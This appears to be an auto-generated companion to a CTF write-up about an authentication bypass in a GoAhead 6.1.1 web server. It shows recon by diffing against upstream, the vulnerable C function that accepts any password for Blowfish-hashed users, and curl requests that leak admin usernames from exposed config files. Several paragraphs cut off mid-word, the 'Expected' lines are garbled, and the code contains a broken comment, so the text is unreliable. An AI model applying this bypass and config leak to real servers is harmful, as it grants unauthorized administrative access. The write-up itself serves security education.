# VULN#005 — Acme Gateway (GoAhead 6.1.1)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EAC3C82A21C26930`
> Repository: Legeek117/battlectf2026_writeups
> Original path: writeups/vuln-research/vuln005-goahead.md
> Source: https://github.com/Legeek117/battlectf2026_writeups/blob/22ceb19d52c85bcfcd4bdc0c2395ebe352178bad/writeups/vuln-research/vuln005-goahead.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `authentication_bypass`
**Platform:** Unknown
**Difficulty:** 

## Description

The given tree's package.json/version string says v6.1.1, and GitHub carries a v6.1.1 release whose notes claim an extensive security-audit patch (11 advisories, 31 internal findings, all Critical/High closed). Diffing the given source against the real upstream v6.1.1 tag shows every file in src/ is substantively behind — the tree matches v6.1.1 in version number only; the actual code is pre-patch. The most impactful regression: websVerifyPasswordFromFile() in src/auth.c authenticates a Blowfish-hashed (BF1:) user with *any* password over HTTP Basic auth (this is exactly advisory GOAHEAD-SA-2026-0001, Critical, listed as fixed in the release notes — but the fix is absent from the shipped tre

## Concept

The given tree's package.json/version string says v6.1.1, and GitHub carries a v6.1.1 release whose notes claim an extensive security-audit patch (11 advisories, 31 internal findings, all Critical/High closed). Diffing the given source against the real upstream v6.1.1 tag shows every file in src/ is substantively behind — the tree matches v6.1.1 in version number only; the actual code is pre-patch. The most impactful regression: websVerifyPasswordFromFile() in src/auth.c authenticates a Blowfish-hashed (BF1:) user with *any* password over HTTP Basic auth (this is exactly advisory GOAHEAD-SA-2026-0001, Critical, listed as fixed in the release notes — but the fix is absent from the shipped tre

## Objective

Reproduce the documented solution for VULN#005 — Acme Gateway (GoAhead 6.1.1) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. Recon — is this really "unmodified" 6.1.1?
- 1. Recon — is this really "unmodified" 6.1.1? (command 2)
- 2. The bug: `src/auth.c` — `websVerifyPasswordFromFile()
- 3. Finding a real username — the config leak

## Tools

curl, strings, file

## Phases

### recon: 1. Recon — is this really "unmodified" 6.1.1?

GoAhead is a long-lived embedded web server (embedthis/goahead on GitHub) with a real history of CVEs (CGI env injection, buffer overflows, digest-auth issues across 3.x–5.x). v6.1.1 does not correspond to any vulnerability I had memorized, so the move is: fetch the actual upstream release and diff. The GitHub release notes for this tag are themselves written *for this CTF* — they credit "BUG|PWN Research" as a reporter, a dead giveaway the advisory list is part of the puzzle, not real GoAhead h

```bash
cat package.json | grep version
    "version": "6.1.1",
```

**Expected:** shows every single .

### recon: 1. Recon — is this really "unmodified" 6.1.1? (command 2)

GoAhead is a long-lived embedded web server (embedthis/goahead on GitHub) with a real history of CVEs (CGI env injection, buffer overflows, digest-auth issues across 3.x–5.x). v6.1.1 does not correspond to any vulnerability I had memorized, so the move is: fetch the actual upstream release and diff. The GitHub release notes for this tag are themselves written *for this CTF* — they credit "BUG|PWN Research" as a reporter, a dead giveaway the advisory list is part of the puzzle, not real GoAhead h

```bash
curl -s https://api.github.com/repos/embedthis/goahead/releases/tags/v6.1.1   # full release body
curl -sL https://github.com/embedthis/goahead/archive/refs/tags/v6.1.1.tar.gz -o official.tar.gz
diff -rq official/goahead-6.1.1/src given/src
```

**Expected:** shows every single .

### analysis: 2. The bug: `src/auth.c` — `websVerifyPasswordFromFile()`

Given (vulnerable) tree: For a Basic-auth request (wp->digest == NULL) against a user whose stored password is BF1:... (Blowfish/bcrypt-style hash), the real verdict from websCheckPassword() is computed correctly into success — and then immediately discarded. The very next line overwrites wp->password with wp->user->password (the stored hash itself). The function then falls through to the final pmatch(wp->password, wp->user->password), comparing the stored hash against itself — which trivially a

```c
PUBLIC bool websVerifyPasswordFromFile(Webs *wp)
{
    char passbuf[ME_GOAHEAD_LIMIT_PASSWORD * 3 + 3];
    bool success;

    assert(wp);
    if (!wp->user && (wp->user = websLookupUser(wp->username)) == 0) {
        trace(5, "verifyUser: Unknown user \"%s\"", wp->username);
        return 0;
    }
    if (sstarts(wp->user->password, "BF1:")) {
        // Blowfish salted hash
        success = websCheckPassword(wp->password, wp->user->password);   /* password);
        wp->password = <REDACTED_SECRET>;        /* password now == stored hash */

    } else if (!wp->encoded) {
        fmt(passbuf, sizeof(passbuf), "%s:%s:%s", wp->username, ME_GOAHEAD_REALM, wp->password);
        wfree(wp->password);
        wp->password = <REDACTED_SECRET>;
        wp->encoded = 1;
    }
    if (wp->digest) {
        success = pmatch(wp->password, wp->digest);
    } else {
        success = pmatch(wp->password, wp->user->password);   /* <-- always true for BF1 now */
    }
    ...
    return success;
}
```

### analysis: 3. Finding a real username — the config leak

The bug needs an *existing* user whose stored hash starts with BF1:. The shipped tree's testroot/auth.txt (project test fixture) has a template: "Admin console (authentication required)"* linking /admin/ — so the route exists (confirmed: unauthenticated GET /admin/ → 401 with WWW-Authenticate: Basic realm="example.com"), but admin: → genuine 401 — this specific account either doesn't exist on the live auth.txt or isn't BF1-hashed. Guessing usernames against /admin/ is expensive: the reverse prox

Documented artifact:
role name=user abilities=view
role name=administrator abilities=user,manage
user name=admin password=<REDACTED_SECRET> roles=administrator

### analysis: 3. Finding a real username — the config leak (command 2)

The bug needs an *existing* user whose stored hash starts with BF1:. The shipped tree's testroot/auth.txt (project test fixture) has a template: "Admin console (authentication required)"* linking /admin/ — so the route exists (confirmed: unauthenticated GET /admin/ → 401 with WWW-Authenticate: Basic realm="example.com"), but admin: → genuine 401 — this specific account either doesn't exist on the live auth.txt or isn't BF1-hashed. Guessing usernames against /admin/ is expensive: the reverse prox

Documented artifact:
route uri=/private/ auth=basic abilities=manage
route uri=/

### analysis: 3. Finding a real username — the config leak (command 3)

The bug needs an *existing* user whose stored hash starts with BF1:. The shipped tree's testroot/auth.txt (project test fixture) has a template: "Admin console (authentication required)"* linking /admin/ — so the route exists (confirmed: unauthenticated GET /admin/ → 401 with WWW-Authenticate: Basic realm="example.com"), but admin: → genuine 401 — this specific account either doesn't exist on the live auth.txt or isn't BF1-hashed. Guessing usernames against /admin/ is expensive: the reverse prox

```bash
curl http://TARGET:7020/config/auth.txt
#   auth.txt - Authorization data for the Acme Gateway admin portal
role name=user abilities=view
role name=administrator abilities=user,manage
user name=svc-acme-prov password=<REDACTED_SECRET> roles=administrator

curl http://TARGET:7020/config/route.txt
route uri=/admin/ auth=basic abilities=manage
route uri=/
```

## Source

- Repository: `Legeek117/battlectf2026_writeups`
- Path: `writeups/vuln-research/vuln005-goahead.md`
- Commit: `22ceb19d52c85bcfcd4bdc0c2395ebe352178bad`
- URL: https://github.com/Legeek117/battlectf2026_writeups/blob/22ceb19d52c85bcfcd4bdc0c2395ebe352178bad/writeups/vuln-research/vuln005-goahead.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
